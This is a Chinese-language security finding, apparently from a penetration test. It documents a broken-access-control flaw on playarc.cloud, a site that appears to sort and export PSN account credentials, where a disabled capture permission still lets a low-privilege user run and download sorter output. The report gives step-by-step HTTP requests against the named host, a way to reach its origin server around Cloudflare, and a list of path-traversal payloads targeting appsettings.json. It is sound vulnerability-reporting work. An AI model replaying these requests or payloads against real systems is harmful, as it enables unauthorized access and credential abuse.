# playarc.cloud：面板权限位 panels.capture=false 在 sorter 面未生效

## 一、原理与适用面

该平台（ASP.NET Core / PS5WebKit）把后台拆成多个「panel」，并在 `GET /api/admin/me`
一次性下发当前会话的权限位：

```json
{"isOwner":false,"isAdmin":false,"isProvider":false,"marketStaff":false,
 "panels":{"structureCurrent":true,"capture":false,"wiki":false,"funds":false,
           "sharedVaults":0,"otp":false,"admin":false,"shop":false,
           "account":true,"accountStorage":false}}
```

`panels.capture` 是 capture 工具链（PSN 账号抓取 / 排序 / 导出）的开关，前端据此渲染菜单。
**但服务端在 sorter 子路由上没有做同样的判定**：capture 面板关闭、角色为普通 User 的会话，
仍然可以驱动 `POST /api/sorter/run`、`POST /api/sorter/run-file`，并读取生成物。

危害形态不是「读到别人的账号」，而是：
- 授权控制失效：被服务端显式关闭的能力（credential 解析/分拣/导出）对低权用户开放；
- 能力外放：sorter 的输出字段正是 `email / password / NPSSO / Secret Key` 这个平台的直接凭据形态；
- 服务端代劳：`run-file` 接受任意上传文件并由服务端解析后再回吐。

同类判据适用于任何「/me 或 /api/me 回吐 `panels{...}` / `permissions{...}` 布尔位」的自研平台：
**权限位很可能只在前端生效**，必须逐个 panel 子工具的读写路由复测。

## 二、前置条件

1. 一个已注册普通账号的会话 Cookie `ps5webkit_admin`（注册 = 匿名邮箱 + 邮件验证，无需审核）；
   该账号 `/api/admin/me` 的 `panels.capture=false`、`isAdmin=false`。
2. 请求带同源头：`Origin: https://<host>`，写面建议再加 `Referer: https://<host>/capture/`。
3. 通道：`curl -k --noproxy '*'`；可 `--resolve playarc.cloud:443:<源站IP>` 直连源站，也可走 Cloudflare
   （两处响应同形）。逐请求间隔 ≥1s，CF 边缘高频会断 TLS（HTTP 000）。

## 三、复现步骤

### 0) 判据锚点：确认自己是低权、capture 面板被关闭

```http
GET /api/admin/me HTTP/1.1
Host: playarc.cloud
Cookie: ps5webkit_admin=<REDACTED>; ps.country=IR
```

```
HTTP 200 / 244B
{"isOwner":false,"isAdmin":false,"isProvider":false,"marketStaff":false,
 "panels":{"structureCurrent":true,"capture":false,"wiki":false,"funds":false,
           "sharedVaults":0,"otp":false,"admin":false,"shop":false,
           "account":true,"accountStorage":false}}
```

若这里 `capture` 为 true，或 `isAdmin` 为 true，则本条判据不成立（属于正常授权）。

### 1) 阳性：驱动 sorter 解析（POST-only 真实路由）

```http
POST /api/sorter/run HTTP/1.1
Host: playarc.cloud
Content-Type: application/json
Origin: https://playarc.cloud
Referer: https://playarc.cloud/capture/
Cookie: ps5webkit_admin=<REDACTED>; ps.country=IR

{"mode":"psn",
 "text":"<<Account Information>>\nAccount : beta@example.com:Passw0rd\nNPSSO : AAAA...(64)\nSecret Key : ABCDEFGHIJKLMNOP12\n<<Finish>>",
 "allRegions":true}
```

```
HTTP 200 / 1459B
{"status":"OK","jobId":"061cf30f3ae04bed","mode":"psn","total":1,"matched":0,"valuable":0,
 "fileCount":13,"zipName":"PSN-Sort_1acc_2026-11-10_0429.zip",
 "summary":"PSN ACCOUNT SORTER … Total 1 … Normal 1 100% … REGIONS R1 1 100%"}
```

判据：**200 + 真实 jobId + total/fileCount 与投喂内容一致**，而不是 401/403。
（`GET`/`OPTIONS` 同路径回 405/404，属正常路由差异，别当成不存在。）

### 2) 阳性：real multipart 上传同样进业务层

```http
POST /api/sorter/run-file HTTP/1.1
Host: playarc.cloud
Content-Type: multipart/form-data; boundary=...
Origin: https://playarc.cloud
Cookie: ps5webkit_admin=<REDACTED>; ps.country=IR

--boundary
Content-Disposition: form-data; name="mode"

psn
--boundary
Content-Disposition: form-data; name="allRegions"

true
--boundary
Content-Disposition: form-data; name="file"; filename="probe_export.txt"
Content-Type: text/plain

<与上一步相同的账号块>
--boundary--
```

```
HTTP 200 / 1459B
{"status":"OK","jobId":"7f6c389068e647df","total":1,"fileCount":13,"zipName":"PSN-Sort_1acc_….zip"}
```

辅助判据（证明是「真的解析」而非固定回显）：同一端点上传**不含凭据**的 probe.txt →
`200 / 1194B`，`jobId=77a320699aa34ae3`、`total=0`。total 随内容变化即服务端确实在解析。

### 3) 阳性：产物清单可读

```http
GET /api/sorter/files/061cf30f3ae04bed HTTP/1.1
Cookie: ps5webkit_admin=<REDACTED>; ps.country=IR
```

```
HTTP 200
{"files":[{"name":"Report.txt"},{"name":"All.txt"},{"name":"05-Normal/accounts_1.txt"},
          {"name":"Seller/Capture.txt"},{"name":"Seller/Seller-Log.txt"},
          {"name":"Telegram-Caption.txt"}, …],"fileCount":13}
```

### 4) 阳性：凭据明文原样导出

```http
GET /api/sorter/file/061cf30f3ae04bed?name=All.txt HTTP/1.1
Cookie: ps5webkit_admin=<REDACTED>; ps.country=IR
```

```
HTTP 200 / 180B / content-type: text/plain; charset=utf-8

<<Account Information>>
Account : beta@example.com:Passw0rd
NPSSO : AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Secret Key : ABCDEFGHIJKLMNOP12
<<Finish>>
```

（以上 email/password/NPSSO/Secret Key 均为投喂的**探测值**，非真实凭据；
真打点时把探测值替换为目标环境自有测试串，并按既有规范脱敏后再落盘。）

附属读取位同样可用：
- `?name=05-Normal/accounts_1.txt` → 200 / 180B，内容同上；
- `?name=Telegram-Caption.txt` → 200 / 17B `"1 accounts\r\nR1 1"`；
- `?name=Seller/Capture.txt` → 200 / 0B（job 内存在但为空）。

### 5) 边界（必须跑，避免把本条夸大成跨用户泄露）

- **job 归属校验方向是成立的**：对 `name` 投 8 种穿越变体
  `../062/05-Normal/accounts_1.txt`、`..%2f..%2fappsettings.json`、`Report.txt%00.png`、
  `./All.txt`、`05-Normal/../All.txt`、`05-Normal%2f..%2fAll.txt`、`../../appsettings.json`、
  `..\..\appsettings.json` → **全部 404 / 66B `{"status":"GONE","message":"این فایل در جاب نیست"}`**；
  只有 URL 编码的 `All%2Etxt` 仍 200（解码后仍在本次 job 清单内，属精确匹配）。
- `jobId=1` → 404 / 17B `{"status":"GONE"}`。
- 对他人 jobId 的横向枚举本轮**未保留完整回显**，因此**不声称「跨 job 读取已证否」**，该轴按未证明处理。
- 零 Cookie 同端点 → 401 / 0B 空体（会话门存在），证明这不是「公开工具」。

## 四、证伪条件（出现任一即本条不成立）

1. 用一个 `panels.capture=true` 的账号做对照，`/api/sorter/run` 与 file 读取行为不同
   （说明存在 panel 校验，只是判据选错）；
2. 该低权会话 `POST /api/sorter/run` 返回 401/403 而非 200+jobId；
3. `GET /api/sorter/file/{jobId}?name=All.txt` 不返回 `text/plain` 原始内容（产物仅内存态）；
4. 同一端点**零 Cookie** 也回 200（则性质是公开工具，需重判）。

实测四条证伪条件均未出现。

## 五、定级依据（medium）

- 不是 high：未读到任何他人的 PSN 账号 / NPSSO；拿到的是「本会话自己投喂内容的解析结果」，
  跨 job 归属未被突破。
- 不是 low：该会话的面板位被服务端**显式关闭**（`panels.capture=false`）却仍能驱动 capture 工具链，
  输出字段正是 `email / pass / NPSSO / Secret Key`（获卡场景的直接凭据形态）；
  `run-file` 接受任意上传并由服务端解析后回吐，是可复用的「凭据处理/导出」能力外放。
- 门槛低：注册 = 匿名邮箱 + 邮件验证，任意人可拿到等价会话。

## 六、常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 401 / 0B 空体 | 没带会话，或 Cookie 失效；先重跑步骤 0 确认会话有效 |
| 403 | 可能被 CF 边缘风控；放慢到 ≥3s/请求，或 `--resolve` 直连源站 |
| 405 / 404 | 用了 GET/OPTIONS；`run`、`run-file` 都是 POST-only |
| 200 但没有 jobId | 命中了 SPA 兜底页；检查 `Content-Type: application/json` 与 body 结构 |
| `total=0` 而非 1 | 投喂文本格式不对；sorter 需要 `<<Account Information>> … <<Finish>>` 包裹块 |
| file 读取 404 `GONE` | `name` 不在本 job 的清单内；先跑步骤 3 拿准确文件名 |
| HTTP 000 | CF 边缘断 TLS，降低频率或换直连源站 |

## 七、可迁移判据（本条的通用价值）

1. 见到 `/api/me`、`/api/admin/me` 回吐 `panels{...}` / `permissions{...}` 布尔位时，
   先取一份关闭态快照（锚点），再对**每个 panel 的子工具路由**分别测写面与读面；
   前端菜单消失 ≠ 服务端拒绝。
2. 判据永远是「**同一会话**：锚点说没有权限 + 目标路由 200 且产出真实业务对象」，
   两者缺一不可；只测一侧容易把「公开工具」或「有权限账号」误判成本漏洞。
3. 有产物的工具（排序/导出/报表）一定要测「产物读取」这一段：
   很多实现把授权做在 `run` 上，却忘了做在 `file` 上。